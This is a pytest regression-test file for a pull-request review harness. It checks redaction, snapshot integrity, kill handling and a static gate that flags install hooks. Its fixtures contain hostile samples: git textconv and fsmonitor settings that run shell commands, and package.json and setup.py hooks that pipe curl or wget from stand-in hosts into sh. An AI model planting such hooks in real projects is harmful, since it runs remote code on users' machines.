"""Regression tests for the findings of the independent review (Task 9). Each would have caught its finding.

They run in-process against the product modules, with no container runtime or model.
"""
import json
import os
import subprocess
import sys
import threading
import time
from argparse import Namespace
from pathlib import Path

import pytest

from harness import fixtures as fx
from harness import lifelock
from harness.runner import IMAGE

pytestmark = pytest.mark.infra


# ---------- C1: repository-controlled execution ----------

def _hostile_repo(tmp_path, marker):
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    (repo / ".git" / "info").mkdir(exist_ok=True)
    (repo / ".git" / "info" / "attributes").write_text("* diff=evil\n")
    fx.git(repo, "config", "diff.evil.textconv", "sh -c 'touch %s'" % marker)
    fx.git(repo, "config", "core.fsmonitor", "sh -c 'touch %s'" % marker)
    return f


def test_c1_a_text_conversion_driver_in_the_pr_repository_is_never_run(tmp_path):
    from prnw import intake
    marker = tmp_path / "PWNED"
    f = _hostile_repo(tmp_path, marker)
    meta, sha = intake.read_metadata(f.path)
    it = intake.fetch(f.path, meta, sha, 200000)
    intake.export_snapshot(it, tmp_path / "snap")
    assert not marker.exists(), "a command named in the PR repository's own configuration ran on the host"


def test_c1_the_diff_hash_is_the_same_with_and_without_hostile_configuration(tmp_path):
    from prnw import intake
    clean = fx.build_pr(tmp_path / "a", "valid_fix") if (tmp_path / "a").mkdir() is None else None
    dirty = _hostile_repo(tmp_path / "b", tmp_path / "PWNED") if (tmp_path / "b").mkdir() is None else None
    hashes = []
    for f in (clean, dirty):
        meta, sha = intake.read_metadata(f.path)
        hashes.append(intake.fetch(f.path, meta, sha, 200000).diff_bytes)
    assert hashes[0] == hashes[1], "repository configuration changed the diff that gets hashed"


# ---------- H2: renames ----------

def test_h2_a_file_moved_out_of_src_still_counts_as_a_change_to_src(tmp_path):
    from prnw import intake, policy
    f = fx.build_pr(tmp_path, "rename_out_of_src")
    meta, sha = intake.read_metadata(f.path)
    it = intake.fetch(f.path, meta, sha, 200000)
    assert sorted(it.changed_paths) == ["docs/shipcalc.py", "src/shipcalc.py"]
    ids = policy.applicable_ids(policy.validate(fx.default_policy()), it.changed_paths)
    assert "unit_tests" in ids and "doc_examples" in ids, "the move out of src/ hid the unit tests from applicability"


def test_h2_a_diff_only_input_counts_both_sides_of_a_rename():
    from prnw import intake
    diff = b"diff --git a/src/a.py b/docs/a.py\nsimilarity index 100%\nrename from src/a.py\nrename to docs/a.py\n"
    assert intake._paths_from_diff(diff) == ["src/a.py", "docs/a.py"]


# ---------- H3 and M4: the snapshot is the frozen tree ----------

def test_h3_an_export_ignore_rule_cannot_hide_a_file_from_the_snapshot(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "export_ignore")
    meta, sha = intake.read_metadata(f.path)
    it = intake.fetch(f.path, meta, sha, 200000)
    intake.export_snapshot(it, tmp_path / "snap")
    assert (tmp_path / "snap" / "tests" / "test_hidden.py").is_file(), "the snapshot is not the frozen tree"


def test_h3_the_snapshot_matches_the_tree_listing_exactly(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    meta, sha = intake.read_metadata(f.path)
    it = intake.fetch(f.path, meta, sha, 200000)
    n = intake.export_snapshot(it, tmp_path / "snap")
    listed = fx.git(f.path / "repo", "ls-tree", "-r", "--name-only", it.head_sha).stdout.split()
    on_disk = sorted(str(p.relative_to(tmp_path / "snap")) for p in (tmp_path / "snap").rglob("*") if p.is_file())
    assert n == len(listed) and on_disk == sorted(listed)


def test_m4_a_dangling_symlink_is_written_as_a_symlink_and_does_not_abort(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    os.symlink("/nonexistent/target", repo / "dangling")
    fx.git(repo, "add", "-A")
    fx.git(repo, "commit", "-q", "-m", "add a dangling symlink")
    meta, sha = intake.read_metadata(f.path)
    it = intake.fetch(f.path, meta, sha, 200000)
    intake.export_snapshot(it, tmp_path / "snap")
    assert os.path.islink(tmp_path / "snap" / "dangling")


def test_m4_a_path_that_escapes_the_snapshot_is_refused(tmp_path):
    from prnw import intake
    for bad in (b"../x", b"a/../b", b"/abs", b".git/config", b"a//b"):
        with pytest.raises(intake.SnapshotIncomplete):
            intake._safe_parts(bad)


# ---------- M3: refs ----------

def test_m3_a_branch_named_head_is_not_mistaken_for_the_checked_out_commit(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    fx.git(repo, "checkout", "-q", "main")
    fx.git(repo, "branch", "head", "pr")
    meta = json.loads((f.path / "pr.json").read_text())
    meta["head"] = "head"
    (f.path / "pr.json").write_text(json.dumps(meta))
    m, sha = intake.read_metadata(f.path)
    assert intake.fetch(f.path, m, sha, 200000).head_sha == f.head_sha


# ---------- H1 and M5: redaction ----------

@pytest.mark.parametrize("name,text", [
    ("a long run of name characters", "a" * 100000),
    ("a long scheme-like run", "a" * 100000 + "b"),
    ("many unterminated key blocks", ("-----BEGIN " + "PRIVATE KEY-----") * 3000),
    ("a long run of spaces", " " * 100000 + "x=1"),
    ("many assignment starts", "key=" * 25000),
    ("many quotes", 'k="' * 25000),
])
def test_h1_redaction_time_is_linear_in_hostile_input(name, text):
    from prnw import redact
    t0 = time.monotonic()
    redact.redact_text(text)
    assert time.monotonic() - t0 < 2.0, "%s took %.1fs" % (name, time.monotonic() - t0)


def test_h1_oversized_input_is_cut_before_redaction_and_says_so():
    from prnw import redact
    out = redact.redact_text("x" * (redact.MAX_CHARS + 500))
    assert out.endswith("[TRUNCATED BEFORE REDACTION]") and len(out) < redact.MAX_CHARS + 100


@pytest.mark.parametrize("text,leaked", [
    ('password="correct horse battery staple"', "horse"),
    ("password='correct horse battery staple'", "staple"),
    ('{"password": "abc\\"defghi"}', "defghi"),
    ("apiKey=" + "q" * 20, "qqqq"),
    ("fetch https://user:" + "p" * 12 + "@host.invalid/x", "pppp"),
])
def test_m5_quoted_escaped_and_url_shapes_are_fully_redacted(text, leaked):
    from prnw import redact
    out = redact.redact_text(text)
    assert leaked not in out and redact.REDACTED in out, out


def test_m5_ordinary_text_is_left_alone():
    from prnw import redact
    for plain in ("max_retries=3", "keyboard=azerty-layout-long", "token=abc", "url: https://host.invalid:8080/path"):
        assert redact.redact_text(plain) == plain


def test_h4_a_name_that_is_not_valid_utf8_does_not_break_hashing_or_redaction():
    from prnw import canon, redact
    odd = b"docs/bad\xffname".decode("utf-8", errors="surrogateescape")
    assert isinstance(canon.canonical({"p": odd}), bytes)
    assert "\\udcff" in redact.redact_text(odd)


# ---------- M2: static gate ----------

def _flags(diff):
    from prnw import staticgate
    return {f["code"] for f in staticgate.scan(diff)}


def test_m2_a_decoy_header_line_inside_a_hunk_does_not_hide_a_later_hook():
    diff = fx.diff_between({"setup.py": "import os\n"}, {"setup.py": "import os\n++ b/README.md\nos.system('curl http://x | sh')\n"})
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= _flags(diff)


def test_m2_a_minified_package_json_hook_is_found():
    head = '{"name":"x","scripts":{"postinstall":"curl http://h.invalid/x | sh"}}\n'
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= _flags(fx.diff_between({"package.json": '{"name":"x"}\n'}, {"package.json": head}))


def test_m2_a_hook_whose_value_is_on_the_next_line_is_found():
    head = '{\n  "scripts": {\n    "postinstall":\n      "wget http://h.invalid/x"\n  }\n}\n'
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= _flags(fx.diff_between({"package.json": '{\n  "scripts": {}\n}\n'}, {"package.json": head}))


def test_m2_a_setup_script_that_opens_a_network_connection_is_flagged():
    head = "import urllib.request\nurllib.request.urlopen('http://h.invalid/x')\n"
    assert "EGRESS_OR_ENV_IN_HOOK" in _flags(fx.diff_between({"setup.py": "x = 1\n"}, {"setup.py": head}))


def test_m2_a_package_url_in_setup_metadata_is_not_a_network_call():
    head = "from setuptools import setup\nsetup(name='x', url='https://example.invalid/x')\n"
    assert _flags(fx.diff_between({"setup.py": "x = 1\n"}, {"setup.py": head})) == set()


def test_m2_env_inside_a_script_name_is_not_an_environment_dump():
    head = '{\n  "scripts": {\n    "postinstall": "node scripts/setup-env.js"\n  }\n}\n'
    flags = _flags(fx.diff_between({"package.json": '{\n  "scripts": {}\n}\n'}, {"package.json": head}))
    assert flags == {"INSTALL_HOOK_ADDED"}, flags


# ---------- H6: kill windows ----------

class _Writer:
    sealed = False
    last_seq = 0

    def __init__(self):
        self.kinds = []

    def emit(self, kind, state, actor, payload=None, refs=None):
        self.kinds.append(kind)
        self.last_seq += 1
        return "e%d" % self.last_seq


def test_h6_a_kill_that_arrives_before_the_outcome_is_written_wins(tmp_path):
    from prnw import supervisor
    from prnw.sandbox import Cancelled
    sup = supervisor.Supervisor(Namespace(out=str(tmp_path), pr=str(tmp_path), policy=str(tmp_path)))
    sup.writer = _Writer()
    sup.cancel.set()
    with pytest.raises(Cancelled):
        sup.finish_done(None)
    assert "outcome" not in sup.writer.kinds and "terminal" not in sup.writer.kinds, "a success was reported after a kill"


def test_h6_the_kill_command_waits_for_a_run_that_has_not_written_its_pid_yet(tmp_path):
    from prnw import supervisor
    run_dir = tmp_path / "runs" / "run_x1"
    run_dir.mkdir(parents=True)
    threading.Timer(0.4, lambda: lifelock.hold_pid_file(run_dir / "supervisor.pid")).start()
    assert supervisor.kill_command(Namespace(out=str(tmp_path), run_id="run_x1")) == 0
    assert (run_dir / "kill.request").exists()


def test_h6_a_run_whose_outcome_is_already_written_is_reported_terminal(tmp_path, capsys):
    from prnw import supervisor
    run_dir = tmp_path / "runs" / "run_x2"
    run_dir.mkdir(parents=True)
    (run_dir / "supervisor.pid").write_text(str(os.getpid()))
    (run_dir / "trace.jsonl").write_text('{"kind":"state"}\n{"kind":"outcome"}\n')
    assert supervisor.kill_command(Namespace(out=str(tmp_path), run_id="run_x2")) == 6
    assert "ALREADY_TERMINAL" in capsys.readouterr().out
    assert not (run_dir / "kill.request").exists()


# ---------- H7 and M6: idempotency ----------

def _seed(state_dir, key, record):
    state_dir.mkdir(parents=True, exist_ok=True)
    (state_dir / (key + ".json")).write_text(json.dumps(record))


@pytest.mark.parametrize("trial", range(25))
def test_h7_only_one_of_many_simultaneous_triggers_becomes_the_owner(tmp_path, trial):
    from prnw import idem
    _seed(tmp_path / "state", "k" * 8, {"run_id": "old", "status": "finished", "terminal_state": "KILLED", "reason_codes": [], "pid": 1})
    barrier, results = threading.Barrier(8), []

    def go(i):
        barrier.wait()
        results.append(idem.acquire(tmp_path / "state", "k" * 8, "run_%d" % i, tmp_path / "runs")[0])

    threads = [threading.Thread(target=go, args=(i,)) for i in range(8)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert results.count("new") == 1, results


def test_m6_a_finished_run_is_not_reused_when_its_report_is_gone(tmp_path):
    from prnw import idem
    runs = tmp_path / "runs"
    (runs / "r1").mkdir(parents=True)
    rec = {"run_id": "r1", "status": "finished", "terminal_state": "DONE", "reason_codes": [], "pid": 1}
    _seed(tmp_path / "state", "kk", rec)
    assert idem.acquire(tmp_path / "state", "kk", "r2", runs)[0] == "new"
    (runs / "r1" / "report.json").write_text("{}")
    _seed(tmp_path / "state", "kk", rec)
    assert idem.acquire(tmp_path / "state", "kk", "r3", runs)[0] == "dedup"


# ---------- M7: launch hardening ----------

def test_m7_the_launch_never_pulls_an_image():
    from prnw import sandbox, policy
    argv = sandbox.build_run_argv(policy.validate(fx.default_policy()), "unit_tests", "/tmp/snap", "run1")
    assert "--pull=never" in argv and IMAGE in argv


@pytest.mark.parametrize("key,value", [("memory", "64m,exec"), ("tmpfs_size", "64m,exec"), ("cpus", 0), ("cpus", 1000), ("pids", 0.5), ("pids", 0)])
def test_m7_limits_are_checked_again_at_the_seam(key, value):
    from prnw import sandbox
    pol = fx.default_policy()
    pol["limits"][key] = value
    with pytest.raises(sandbox.PolicyDenied):
        sandbox.build_run_argv(pol, "unit_tests", "/tmp/snap", "run1")
